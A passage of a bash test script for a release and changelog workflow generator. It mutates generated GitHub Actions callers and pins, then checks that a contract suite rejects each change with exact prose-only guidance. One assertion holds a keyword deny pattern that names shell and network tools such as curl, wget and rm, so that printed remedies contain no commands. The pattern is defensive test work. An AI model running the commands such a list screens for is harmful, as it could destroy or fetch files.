write_generated_fixture "$held_snapshot/.github/workflows/release.yml" \
  release-snapshot "$sha" --require-downstream-completion
write_generated_fixture "$held_snapshot/scripts/changelog-contract.test.sh" \
  contract-test "$sha" --require-downstream-completion
schedule_adopter_script "$held_snapshot" '
  if [ "$status" -eq 0 ]; then pass "selected gateway completion gate is accepted"; else fail "selected gateway completion gate is rejected: $(grep -m 1 "^FAIL" "$ADOPTER_LOG")"; fi
'
python3 - "$held_snapshot/.github/workflows/release.yml" <<'PY_MUTATE_HOLD'
import sys
path = sys.argv[1]
text = open(path).read()
old = '      require_completion: true'
assert text.count(old) == 2
text = text.replace(old, '      require_completion: false', 1)
open(path, 'w').write(text)
PY_MUTATE_HOLD
schedule_adopter_script "$held_snapshot" '
  if [ "$status" -ne 0 ]; then pass "removing the protected preflight completion check is rejected"; else fail "removing the protected preflight completion check was accepted"; fi
'
write_generated_fixture "$held_snapshot/.github/workflows/release.yml" \
  release-snapshot "$sha"
schedule_adopter_script "$held_snapshot" '
  if [ "$status" -ne 0 ]; then pass "removing selected downstream policy is rejected"; else fail "removing selected downstream policy was accepted"; fi
'
assert_mutable_verification_path_rejected "$snapshot_adopter" release-snapshot snapshot-mutable-path
assert_release_path_mutation_rejected "$snapshot_adopter" release-snapshot snapshot-capture-path-override \
  add_capture_path_override 'overrides the runner-managed PATH before release verification (#1717)'
assert_release_path_mutation_rejected "$snapshot_adopter" release-snapshot snapshot-job-path-override \
  add_verify_job_path_override 'overrides the runner-managed PATH before release verification (#1717)'
assert_release_path_mutation_rejected "$snapshot_adopter" release-snapshot snapshot-late-path-capture \
  move_capture_after_lifecycle_scripts 'does not capture trusted release verification runtime inputs (#1717)'

# The emitted suite runs each release caller's verify job on a package-less
# tree whose executable scripts/release-verify.sh runs on Node (#1906). Each
# mutation below also moves the pinned pre-credential or verification digest,
# so its case requires the package-less check's own reason, which the suite
# reports beside the digest's.
mutate_snapshot_release() { # mutate_snapshot_release <adopter> <old> <new>
  python3 - "$1/.github/workflows/release.yml" "$2" "$3" <<'PY'
import sys
path, old, new = sys.argv[1:4]
text = open(path, encoding="utf-8").read()
if text.count(old) != 1:
    raise SystemExit(f"mutation anchor occurs {text.count(old)} times, expected once: {old!r}")
open(path, "w", encoding="utf-8").write(text.replace(old, new))
PY
}
set_setup_node_condition() { # set_setup_node_condition <adopter> <condition>
  local setup_node
  setup_node="$(sed -n 's/^      - uses: \(actions\/setup-node@.*\)$/\1/p' "$1/.github/workflows/release.yml")"
  mutate_snapshot_release "$1" \
    "      - uses: $setup_node
        if: steps.release-version.outputs.selected == 'true'
" \
    "      - uses: $setup_node
        if: $2
"
}
gate_setup_node_on_package_json() {
  set_setup_node_condition "$1" "steps.release-version.outputs.selected == 'true' && hashFiles('package.json') != ''"
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot setup-node gated on package.json (#1906)" gate_setup_node_on_package_json \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'
# Changed modeled conditions are refused before any condition expression is read.
gate_setup_node_on_package_glob() {
  set_setup_node_condition "$1" "steps.release-version.outputs.selected == 'true' && hashFiles('**/package.json') != ''"
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot setup-node gated on a glob (#1906)" gate_setup_node_on_package_glob \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'
# Order is the property: Node installed after the runtime is captured never
# reaches the hook, however the check happens to collect the steps.
install_node_after_runtime_capture() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys
path = sys.argv[1]
lines = open(path, encoding="utf-8").read().split("\n")
starts = [index for index, line in enumerate(lines) if line.startswith("      - ")]
setup = next(index for index in starts if lines[index].startswith("      - uses: actions/setup-node@"))
capture = starts[starts.index(setup) + 1]
if lines[capture] != "      - name: Capture trusted release verification runtime":
    raise SystemExit("setup-node is no longer directly followed by the runtime capture")
after_capture = starts[starts.index(capture) + 1]
lines[setup:after_capture] = lines[capture:after_capture] + lines[setup:capture]
open(path, "w", encoding="utf-8").write("\n".join(lines))
PY
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot setup-node after the runtime capture (#1906)" install_node_after_runtime_capture \
  "does not give a package-less verification hook the configured Node $package_less_node_version (#1906)"
pass_package_less_tree_without_hook() {
  mutate_snapshot_release "$1" \
    '            echo "::error::No package.json and no executable scripts/release-verify.sh: nothing verifies this tree before the snapshot. Commit scripts/release-verify.sh (#1206)."
            exit 1
' \
    '            echo "::error::No package.json and no executable scripts/release-verify.sh: nothing verifies this tree before the snapshot. Commit scripts/release-verify.sh (#1206)."
            exit 0
'
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot passing a package-less tree without a verification hook (#1906)" pass_package_less_tree_without_hook \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'
# Failing is not refusing: a caller that runs the absent hook anyway fails on a
# package-less tree for an incidental reason (no such file), which must not
# count as the refusal the snapshot depends on.
run_absent_hook_on_package_less_tree() {
  mutate_snapshot_release "$1" \
    '            echo "::error::No package.json and no executable scripts/release-verify.sh: nothing verifies this tree before the snapshot. Commit scripts/release-verify.sh (#1206)."
            exit 1
' \
    '            verification_status=0
            run_clean scripts/release-verify.sh || verification_status=$?
'
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot failing a package-less tree without its refusal (#1906)" run_absent_hook_on_package_less_tree \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'
# The suite runs with the step's own env:, never one the check supplies: a
# verification PATH that does not come from the runtime capture never sees the
# configured Node, whatever the check would have injected.
verify_on_fixed_system_path() {
  mutate_snapshot_release "$1" \
    '          RELEASE_VERIFICATION_PATH: ${{ steps.release-verification-runtime.outputs.path }}
' \
    '          RELEASE_VERIFICATION_PATH: /usr/bin:/bin
'
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot verifying on a fixed system PATH (#1906)" verify_on_fixed_system_path \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'
# An env expression the check does not know is refused, never resolved to empty.
verify_with_an_unknown_expression() {
  mutate_snapshot_release "$1" \
    '          PACKAGE_VERSION: ${{ steps.release-version.outputs.package-version }}
          RELEASE_VERIFICATION_PATH:' \
    '          PACKAGE_VERSION: ${{ inputs.version }}
          RELEASE_VERIFICATION_PATH:'
}
expect_release_mode_rejection release-snapshot \
  "release-snapshot verifying with an env expression the check cannot evaluate (#1906)" verify_with_an_unknown_expression \
  'cannot safely model package-less verification from a caller that differs from its pinned steps (#1906)'

expected_release_fallback='    fail "$release_workflow is not a generated release caller at $CONTRACT_REF. Inspect the existing release workflow and repository configuration to determine its mode and all custom generator options. Regenerate the complete caller set at $CONTRACT_REF in a clean temporary checkout, review the full diff, then replace the committed set together. Supported release modes are release-node, release-artifact for GitHub Release assets, and release-snapshot when the release workflow publishes nothing."'
grep -Fqx "$expected_release_fallback" "$emitted" \
  && pass "release-specific unknown-provenance fallback is prose-only" \
  || fail "release-specific unknown-provenance fallback diverged or included an unapproved command"

unknown_release="$tmproot/adopter-unrecognized-release"
if caller_case_prepare "$(basename "$unknown_release")" owner_107; then
  build_adopter "$unknown_release" yes generated-artifacts-with-adr-index
  sed -i '/^# Generated by verJSON\/\.github scripts\/gen-changelog-caller\.sh release-node /d' \
    "$unknown_release/.github/workflows/release.yml"
fi
schedule_adopter_script "$unknown_release" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a release workflow without recognized provenance"
else
  unknown_release_finding="$(grep -F 'Affected member: .github/workflows/release.yml;' "$ADOPTER_LOG")"
  unknown_release_guidance="${unknown_release_finding#*Affected member: .github/workflows/release.yml; }"
  expected_unknown_release_guidance='its mode cannot be established by this check; possible modes are release-node, release-artifact, release-snapshot. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command. Name the mode this repository already adopted: release-artifact publishes GitHub Release assets, and release-snapshot publishes nothing from the release workflow.'
  [ "$unknown_release_guidance" = "$expected_unknown_release_guidance" ] \
    && [ -s "$unknown_release/.github/workflows/release.yml" ] \
    && pass "unrecognized release provenance is rejected with exact prose-only guidance" \
    || fail "unrecognized release provenance guidance diverged or included a command: ${unknown_release_guidance:-<no release guidance>}"
fi
SCHED_SCRIPT
)"

# --------------------------------------------------------------------------
# release-node refuses an unpublishable package BEFORE the snapshot (#1206).
#
# node-release.yml only ever runs as `publish`, so by the time it can read
# package.json, changelog-release.yml has already consumed NEXT/, written the
# immutable CHANGELOG/<version>.md, committed, tagged and pushed. Failing there
# leaves a permanently red run over a release that completed and cannot be
# re-cut. The refusal therefore also lives in `verify`, which `snapshot`
# declares in `needs:` — the only place in the caller that still precedes the
# irreversible push. The step is executed here rather than grepped for: a
# diagnostic present as text but unreachable as code is the failure this
# assertion exists to catch.
# --------------------------------------------------------------------------

read_generated_fixture node_release release-node "$sha"
private_guard="$tmproot/private-guard.sh"
awk '
  /^  snapshot:$/ { exit }
  /^      - name: Refuse a package this release can never publish$/ { found = 1; next }
  found && /^        run: \|$/ { body = 1; next }
  body && /^      - / { exit }
  body { sub(/^          /, ""); print }
' <<<"$node_release" >"$private_guard"

run_private_guard() {
  ( cd "$1" && bash -euo pipefail "$private_guard" ) >"$tmproot/guard.out" 2>&1
}

if [ -s "$private_guard" ] && bash -n "$private_guard" 2>"$tmproot/guard.syntax"; then
  guard_ok="$tmproot/guard-publishable"
  mkdir -p "$guard_ok"
  printf '%s\n' '{"name":"@verjson/thing","version":"0.0.0"}' >"$guard_ok/package.json"
  guard_private="$tmproot/guard-private"
  mkdir -p "$guard_private"
  printf '%s\n' '{"name":"@verjson/thing","version":"0.0.0","private":true}' \
    >"$guard_private/package.json"
  run_private_guard "$guard_ok" \
    && pass "release-node's pre-snapshot guard passes a publishable package" \
    || fail "release-node's pre-snapshot guard rejected a publishable package: $(cat "$tmproot/guard.out")"
  if run_private_guard "$guard_private"; then
    fail "release-node's pre-snapshot guard accepted a private:true package"
  else
    grep -qi 'private' "$tmproot/guard.out" \
      && pass "release-node refuses a private:true package before the snapshot, naming the cause" \
      || fail "release-node's pre-snapshot refusal does not name private: $(cat "$tmproot/guard.out")"
  fi
else
  fail "release-node emits no executable pre-snapshot guard against an unpublishable package"
fi

stripped_guard_adopter="$tmproot/adopter-stripped-private-guard"
if caller_case_prepare "$(basename "$stripped_guard_adopter")" owner_108; then
  build_adopter "$stripped_guard_adopter"
  WORKFLOW="$stripped_guard_adopter/.github/workflows/release.yml" python3 - <<'PY'
import os

path = os.environ["WORKFLOW"]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = next(
    i
    for i, line in enumerate(lines)
    if line.strip() == "- name: Refuse a package this release can never publish"
)
end = next(
    i for i in range(start + 1, len(lines)) if lines[i].startswith("      - ")
)
open(path, "w", encoding="utf-8").writelines(lines[:start] + lines[end:])
PY
fi
schedule_adopter_script "$stripped_guard_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'release.yml does not refuse a private, unpublishable package before the snapshot is tagged (#1206)' \
  "emitted suite rejects a release-node caller whose pre-snapshot refusal was deleted (#1206)" \
  "emitted suite accepted a release-node caller with its pre-snapshot refusal deleted"
SCHED_SCRIPT
)"


# --------------------------------------------------------------------------
# The generated adopter set is atomic (#1369, requirement 5)
# --------------------------------------------------------------------------
#
# The set is one artifact spread across several files, all pinned to one
# contract commit. Regenerating a strict subset leaves the rest behind, and
# until now the invariant "these move together" was carried only by prose in
# the generated headers and by a Renovate grouping rule -- neither of which
# reddens when a human regenerates half the set by hand.
#
# `stale_pin` reproduces exactly that: the named member keeps the pin it had
# before the others advanced. A real older commit is not used because CI
# checks this repository out at fetch-depth 1, so HEAD~1 does not exist there;
# the comparison under test is between the pin a member CLAIMS and the pin the
# set was generated at, and a rewritten claim exercises it identically.
stale_contract_ref="00112233445566778899aabbccddeeff00112233"

stale_pin() { # stale_pin <dir> <member-path>
  # Only the two pin-declaration forms the generator emits are rewritten. A
  # blanket 40-hex substitution would also truncate CONTRACT_SHA256, and the
  # case would then pass for the wrong reason.
  sed -i -E \
    -e "/^# Generated by verJSON\\/\\.github scripts\\/gen-changelog-caller\\.sh /s/[0-9a-f]{40}/$stale_contract_ref/" \
    -e "/^# CONTRACT_REF=/s/[0-9a-f]{40}/$stale_contract_ref/" \
    -e "/^CONTRACT_REF=\"/s/[0-9a-f]{40}/$stale_contract_ref/" \
    "$1/$2"
}

# The other pin-declaration mutator, defined beside stale_pin because both
# rewrite the same two declaration forms and both are used from more than one
# section: this one leaves a member claiming two pins, which is the only arm
# that can report the suite's own copy.
duplicate_pin_line() {
  sed -i -E -e '/^CONTRACT_REF="/p' "$1"
}

set_atomicity_seq=0
expect_set_divergence_named() {
  # expect_set_divergence_named <member-path>
  local member="$1" caller="${2:-workflow}" dir
  set_atomicity_seq=$((set_atomicity_seq + 1))
  dir="$tmproot/set-atomicity-$set_atomicity_seq"
  build_adopter "$dir" yes "$caller"
  stale_pin "$dir" "$member"
  schedule_adopter_script "$dir" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a set with $member left at an earlier contract commit"
else
  grep -qF "$member" "$ADOPTER_LOG" \
    && grep -qF "$stale_contract_ref" "$ADOPTER_LOG" \
    && grep -qF "$sha" "$ADOPTER_LOG" \
    && pass "a subset regeneration naming $member reports both contract commits" \
    || fail "rejecting $member did not name the member and both commits: $(tr '\n' ' ' <"$ADOPTER_LOG" | tail -c 400)"
fi
SCHED_SCRIPT
)"
}

# Every member of the set, not just the one that motivated the check. A member
# the enumeration forgets is a member a subset regeneration may leave behind.
expect_set_divergence_named .github/workflows/changelog.yml
expect_set_divergence_named .github/workflows/changelog-contract.yml
expect_set_divergence_named .github/workflows/release.yml
expect_set_divergence_named .github/workflows/release-propose.yml
expect_set_divergence_named scripts/render-next.sh
expect_set_divergence_named scripts/gen-adr-index.sh generated-artifacts-with-adr-index
expect_set_divergence_named scripts/gen-adr-index.test.sh generated-artifacts-with-adr-index

# Every enumerated member is a path the generator can actually WRITE. A member
# no mode produces is dead enumeration that ships to ~95 repositories: it can
# never fire, and the remedy it would print names a mode that does not write
# that path. The generator's usage block is the authority on which mode writes
# where, so the enumeration is checked against it rather than against a second
# hand-kept list that can drift the same way.
generator_output_paths="$(awk '
  /# Usage:/ { in_usage = 1; next }
  in_usage {
    line = $0
    sub(/^[[:space:]]*#[[:space:]]*/, "", line)
    if (line !~ /^scripts\/gen-changelog-caller\.sh /) { in_usage = 0; next }
    sub(/^scripts\/gen-changelog-caller\.sh [^ ]+ /, "", line)
    if (index(line, " > ")) sub(/^.* > /, "", line)
    else sub(/^.* /, "", line)
    sub(/[[:space:]]+#.*/, "", line)
    print line
  }
' "$gen")"
enumerated_members="$(sed -nE 's|^generated_set_check +([^ ]+) .*$|\1|p' "$emitted")"
if grep -qF 'flags="${6:-}"' "$emitted"; then
  fail "the emitted generated-set checker retains an unused generator flags argument"
else
  pass "the emitted generated-set checker omits the unused generator flags argument"
fi
if grep -qF "'generated-artifacts|generated-artifacts-with-adr-index|workflow' ''" "$emitted"; then
  fail "the changelog caller retains an empty argument before its remedy note"
else
  pass "the changelog caller passes its mode-specific remedy note in the right position"
fi
if grep -qF "'release-node|release-artifact|release-snapshot' ''" "$emitted"; then
  fail "the release caller retains an empty argument before its remedy note"
else
  pass "the release caller passes its mode-specific remedy note in the right position"
fi
unwritable_members=''
while read -r member; do
  [ -n "$member" ] || continue
  grep -qxF "$member" <<<"$generator_output_paths" || unwritable_members="$unwritable_members $member"
done <<<"$enumerated_members"
[ -n "$enumerated_members" ] \
  || fail "no set members were enumerated; the extraction above stopped matching the emitted suite"
[ -z "$unwritable_members" ] \
  && pass "every enumerated set member is a path some generator mode writes" \
  || fail "the set enumerates members no generator mode writes:$unwritable_members"

# Every changelog-contract generator output is covered by the set check.
# `codeowners` is a required member (ADR 0210) but carries no pin header, so it
# is held by its own digest check in the emitted suite rather than by the
# header-pin set enumeration below.
contract_generator_output_paths="$(grep -Fvx '.github/CODEOWNERS' <<<"$generator_output_paths" | sort -u)"
unlisted_outputs=''
while read -r output; do
  [ -n "$output" ] || continue
  grep -qxF "$output" <<<"$enumerated_members" || unlisted_outputs="$unlisted_outputs $output"
done <<<"$contract_generator_output_paths"
[ -n "$contract_generator_output_paths" ] \
  || fail "no contract generator outputs discovered; extraction above stopped matching usage"
[ -z "$unlisted_outputs" ] \
  && pass "every contract generator output is enumerated for set validation" \
  || fail "contract generator outputs are missing from set validation:$unlisted_outputs"

# Repair guidance cannot safely reproduce every adopter mode and option.
# Require a verified mode hint and full-set instructions, with no command.
known_remedy="$tmproot/adopter-changelog-remedy"
if caller_case_prepare "$(basename "$known_remedy")" owner_109; then
  build_adopter "$known_remedy" yes generated-artifacts-with-adr-index
  stale_pin "$known_remedy" .github/workflows/changelog.yml
fi
run_adopter "$known_remedy"
sync_last_rejection
known_finding="$(grep -F '.github/workflows/changelog.yml is still at' "$tmproot/run.out")"
known_guidance="${known_finding#*Affected member: .github/workflows/changelog.yml; }"
expected_known_guidance='mode hint: generated-artifacts-with-adr-index; verify it against existing artifacts. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command. Name the mode this repository already adopted: generated-artifacts-with-adr-index also wires adr-index: true and the pinned scripts/gen-adr-index.sh, and workflow is the compatibility alias.'
[ "$known_guidance" = "$expected_known_guidance" ] \
  && pass "known-mode repair guidance matches the approved prose exactly" \
  || fail "known-mode repair guidance diverged: $known_guidance"

unknown_remedy="$tmproot/adopter-changelog-remedy-unknown"
if caller_case_prepare "$(basename "$unknown_remedy")" owner_110; then
  build_adopter "$unknown_remedy" yes generated-artifacts-with-adr-index
  rm -f "$unknown_remedy/.github/workflows/changelog.yml"
fi
run_adopter "$unknown_remedy"
sync_last_rejection
unknown_finding="$(grep -F '.github/workflows/changelog.yml is absent' "$tmproot/run.out")"
unknown_guidance="${unknown_finding#*Affected member: .github/workflows/changelog.yml; }"
expected_unknown_guidance='its mode cannot be established by this check; possible modes are generated-artifacts, generated-artifacts-with-adr-index, workflow. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command. Name the mode this repository already adopted: generated-artifacts-with-adr-index also wires adr-index: true and the pinned scripts/gen-adr-index.sh, and workflow is the compatibility alias.'
[ "$unknown_guidance" = "$expected_unknown_guidance" ] \
  && pass "unknown-mode repair names possible modes and exact safe guidance" \
  || fail "unknown-mode repair guidance diverged or included a command: ${unknown_guidance:-<no changelog.yml finding>}"

# --------------------------------------------------------------------------
# Generated-set repair guidance is prose only (#1369)
# --------------------------------------------------------------------------
#
# These findings cannot reconstruct every adopter's mode-specific options, and
# a shell redirection truncates a target before generation succeeds. The test
# below verifies that every affected member is named and that the diagnostic
# prints no executable generation or redirection command.
paste_safety="$tmproot/adopter-remedy-paste-safety"
build_adopter "$paste_safety" yes generated-artifacts-with-adr-index
# Emptying a member drives the arm that fires whatever pin form it declares, so
# one run collects a finding -- and therefore a remedy -- for every member at
# once. The suite's own copy is excluded because the adopter has to run it.
#
# A member the fixture does not carry is a FAILURE, not a skip. Skipping it
# drops it from $paste_safety_members, which is the very list the non-vacuity
# pin below is computed from -- so a fixture that stopped writing every member
# would satisfy that pin with an empty set and report the paste-safety scan as
# covering members it never emptied. The adopter this section builds is the
# full-set one, so every enumerated member must be present in it by
# construction; if one is not, the enumeration and the fixture have diverged
# and that is the thing worth reporting.
paste_safety_members=''
paste_safety_absent=''
while read -r member; do
  [ -n "$member" ] || continue
  [ "$member" = scripts/changelog-contract.test.sh ] && continue
  if [ ! -f "$paste_safety/$member" ]; then
    paste_safety_absent="$paste_safety_absent $member"
    continue
  fi
  : >"$paste_safety/$member"
  paste_safety_members="$paste_safety_members $member"
done <<<"$enumerated_members"
[ -z "$paste_safety_absent" ] \
  && pass "the paste-safety fixture carries every enumerated set member" \
  || fail "the paste-safety fixture is missing:$paste_safety_absent; those members were never emptied, so the non-vacuity pin below is computed from a short list"
if run_adopter "$paste_safety"; then
  fail "emitted suite accepted generated members emptied to zero bytes"
else
  pass "emitted suite rejects generated members emptied to zero bytes"
fi
paste_safety_unreported=''
for member in $paste_safety_members; do
sync_last_rejection
  grep -qF "Affected member: $member;" "$tmproot/run.out" \
    || paste_safety_unreported="$paste_safety_unreported $member"
done
[ -z "$paste_safety_unreported" ] \
  && pass "every set member emits a remedy this scan can inspect" \
  || fail "no remedy was emitted for:$paste_safety_unreported; the paste-safety scan below is vacuous for them"
# Every generated-set finding carries prose guidance only. This checker
# cannot recover every caller-specific option from the target workflow, and a
# shell redirect truncates the destination before generation succeeds.
sync_last_rejection
remedy_guidance="$(grep -F 'Regenerate the complete generated set' "$tmproot/run.out" || true)"
[ -n "$remedy_guidance" ] \
  && grep -qF 'Generate into a clean temporary checkout, review the full diff, then replace the committed set together.' <<<"$remedy_guidance" \
  && grep -qF 'This diagnostic intentionally prints no single-file command.' <<<"$remedy_guidance" \
  && ! grep -qF 'scripts/gen-changelog-caller.sh ' <<<"$remedy_guidance" \
  && ! grep -qF '>' <<<"$remedy_guidance" \
  && ! grep -qF '|' <<<"$remedy_guidance" \
  && ! grep -qF '`' <<<"$remedy_guidance" \
  && ! grep -qF '&&' <<<"$remedy_guidance" \
  && ! grep -qF '||' <<<"$remedy_guidance" \
  && ! grep -Eq '(^|[[:space:]])(rm|mv|cp|bash|sh|python[0-9]*|git|curl|wget|node)([[:space:]]|$)' <<<"$remedy_guidance" \
  && pass "generated-set findings do not print executable single-file commands or redirects" \
  || fail "generated-set guidance is missing or still prints a command that can truncate an adopter file"

paste_safety_unidentified=''
for member in $paste_safety_members; do
  grep -qF "Affected member: $member;" <<<"$remedy_guidance" \
    || paste_safety_unidentified="$paste_safety_unidentified $member"
done
[ -z "$paste_safety_unidentified" ] \
  && pass "every generated-set member receives its own repair guidance" \
  || fail "no generated-set guidance identifies:$paste_safety_unidentified"

generated_set_check_body="$(awk '/^generated_set_check\(\) \{/,/^\}/' "$gen")"
# That range ends at the first line that is `}` alone, so a dedented brace in
# the body would truncate it silently and the -gt 0 guards below would still
# hold. generated_set_note is called from nowhere else in the generator, so
# requiring the body to carry every call site in the file catches a truncation
# that drops arms, which is the truncation that matters here.
arm_findings="$(grep -c 'generated_set_note ' <<<"$generated_set_check_body" || true)"
arm_findings_in_generator="$(grep -c 'generated_set_note ' "$gen" || true)"
arm_findings_shared_remedy="$(grep -c 'generated_set_note .*\$remedy"$' <<<"$generated_set_check_body" || true)"

# Every line of the body that mentions `remedy` is classified, and a line that
# fits no class FAILS. A line either reads $remedy only, or is the local
# declaration, or is one of exactly two compositions written out here in full.
# There is no fourth class, so an append, a rewrite, a third composition or a
# form nobody has thought of all land in $remedy_unaccounted rather than having
# to be recognised. Exactly one of each composition is required: a second copy
# of one would keep any count-balancing pin happy while changing what an arm
# below it emits.
#
# The reach of this pin is the NAME, and that bound is real. The filter below
# selects lines containing the substring `remedy`, so a write that never spells
# the name escapes it entirely -- assembling the variable name in another
# parameter and writing through `printf -v`, `eval`, `declare -g`, or a
# `local -n` alias. Such a line is not merely unclassified, it is never
# examined. Closing that would mean interpreting the body rather than reading
# it, which is a different kind of check; it is recorded here as a known limit
# so a later reader does not mistake "every form is caught" for what this
# asserts. Every form that does name $remedy is caught and fails closed.
remedy_decls=0
remedy_from_mode=0
remedy_from_declared=0
remedy_unaccounted=''
while IFS= read -r remedy_line; do
  case "$remedy_line" in *remedy*) ;; *) continue ;; esac
  # Two classes of line cannot modify anything, by bash's own parse rather than
  # by this suite's judgement: a line whose first non-blank character is `#`,
  # and the function opener, whose signature comment names the remedy arguments.
  # Everything else is classified in full, `#` included, since a `#` this loop
  # decided to treat as a comment could hide an assignment behind it.
  grep -qE '^ *#' <<<"$remedy_line" && continue
  grep -qE '^generated_set_check\(\) \{ *#' <<<"$remedy_line" && continue
  remedy_rest="${remedy_line//\$remedy/}"
  remedy_rest="${remedy_rest//\$\{remedy\}/}"
  remedy_rest="${remedy_rest//generated_set_remedy/}"
  case "$remedy_rest" in *remedy*) ;; *) continue ;; esac
  if grep -qxE ' *local .* remedy .*' <<<"$remedy_line"; then
    remedy_decls=$((remedy_decls + 1))
  elif grep -qxE ' *remedy="\$\(generated_set_remedy "\$mode" "\$rel" "\$note"\)"' <<<"$remedy_line"; then
    remedy_from_mode=$((remedy_from_mode + 1))
  elif grep -qxE ' *remedy="\$\(generated_set_remedy "\$declared" "\$rel" "\$note"\)"' <<<"$remedy_line"; then
    remedy_from_declared=$((remedy_from_declared + 1))
  else
    remedy_unaccounted="$remedy_unaccounted [$remedy_line]"
  fi
done <<<"$generated_set_check_body"

# The $mode composition is the only one in scope for the first four arms, so it
# must precede the first arm: an arm reached before any composition would append
# an unset $remedy, which no count above would notice.
remedy_mode_line="$(grep -nE ' *remedy="\$\(generated_set_remedy "\$mode"' <<<"$generated_set_check_body" | sed -n '1s/:.*//p')"
remedy_first_arm_line="$(grep -n 'generated_set_note ' <<<"$generated_set_check_body" | sed -n '1s/:.*//p')"

{ [ "$arm_findings" -gt 0 ] \
  && [ "$arm_findings" = "$arm_findings_in_generator" ] \
  && [ "$arm_findings" = "$arm_findings_shared_remedy" ] \
  && [ "$remedy_decls" -eq 1 ] \
  && [ "$remedy_from_mode" -eq 1 ] \
  && [ "$remedy_from_declared" -eq 1 ] \
  && [ -z "$remedy_unaccounted" ] \
  && [ -n "$remedy_mode_line" ] && [ -n "$remedy_first_arm_line" ] \
  && [ "$remedy_mode_line" -lt "$remedy_first_arm_line" ]; } \
  && pass "every generated_set_check arm emits one unmodified composed remedy, so a driven arm stands in for the undriven ones" \
  || fail "generated_set_check no longer emits one unmodified composed remedy for all its arms, so the arms this section does not drive can emit a remedy it never runs ($arm_findings_shared_remedy of $arm_findings findings append \$remedy; the generator holds $arm_findings_in_generator arms in total; $remedy_decls declarations, $remedy_from_mode \$mode and $remedy_from_declared \$declared compositions, each wanted exactly once; first composition at body line ${remedy_mode_line:-none} against first arm at ${remedy_first_arm_line:-none}; lines touching \$remedy that fit no permitted form:${remedy_unaccounted:- none})"

remedy_scan="$tmproot/remedy-scan.out"
sync_last_rejection
custom_modes="$tmproot/adopter-remedy-custom-modes"
if caller_case_prepare "$(basename "$custom_modes")" owner_111; then
  cat "$tmproot/run.out" >"$remedy_scan"

  build_adopter "$custom_modes" yes generated-artifacts-with-adr-index
  write_generated_fixture "$custom_modes/.github/workflows/release.yml" \
    release-artifact "$sha" --build-runner ubuntu-24.04
  write_generated_fixture "$custom_modes/.github/workflows/changelog-contract.yml" \
    pr-gate "$sha" --untrusted-runner linux-x64
  grep -qF -- '--build-runner ubuntu-24.04' "$custom_modes/.github/workflows/release.yml" \
    && pass "custom release-artifact fixture records its build-runner option" \
    || fail "custom release-artifact fixture lost its build-runner option"
  grep -qF 'runs-on: [linux-x64]' "$custom_modes/.github/workflows/changelog-contract.yml" \
    && pass "custom pr-gate fixture records its untrusted-runner option" \
    || fail "custom pr-gate fixture lost its untrusted-runner option"
  stale_pin "$custom_modes" .github/workflows/release.yml
  stale_pin "$custom_modes" .github/workflows/changelog-contract.yml
fi
schedule_adopter_script "$custom_modes" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted custom release callers with stale pins"
else
release_finding="$(grep -F 'Affected member: .github/workflows/release.yml;' "$ADOPTER_LOG")"
release_guidance="${release_finding#*Affected member: .github/workflows/release.yml; }"
pr_gate_finding="$(grep -F 'Affected member: .github/workflows/changelog-contract.yml;' "$ADOPTER_LOG")"
pr_gate_guidance="${pr_gate_finding#*Affected member: .github/workflows/changelog-contract.yml; }"
expected_release_guidance='mode hint: release-artifact; verify it against existing artifacts. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command. Name the mode this repository already adopted: release-artifact publishes GitHub Release assets, and release-snapshot publishes nothing from the release workflow.'
expected_pr_gate_guidance='mode hint: pr-gate; verify it against existing artifacts. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command.'
[ "$release_guidance" = "$expected_release_guidance" ] && [ "$pr_gate_guidance" = "$expected_pr_gate_guidance" ] \
  && pass "custom stale caller guidance preserves exact safe prose and mode hints" \
  || fail "custom stale caller guidance diverged or included a command: ${release_guidance:-<no release guidance>} ${pr_gate_guidance:-<no pr-gate guidance>}"
fi
SCHED_SCRIPT
)"

paste_modes="$tmproot/adopter-remedy-paste-modes"
if caller_case_prepare "$(basename "$paste_modes")" owner_112; then
  build_adopter "$paste_modes" yes generated-artifacts-with-adr-index
  stale_pin "$paste_modes" .github/workflows/changelog.yml
  sed -i '/^# Generated by verJSON\/\.github scripts\/gen-changelog-caller\.sh /d' "$paste_modes/.github/workflows/changelog.yml"
fi
schedule_adopter_script "$paste_modes" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted a generated caller with unknown mode provenance"
else
  stale_guidance="$(grep -F 'Affected member: .github/workflows/changelog.yml;' "$ADOPTER_LOG")"
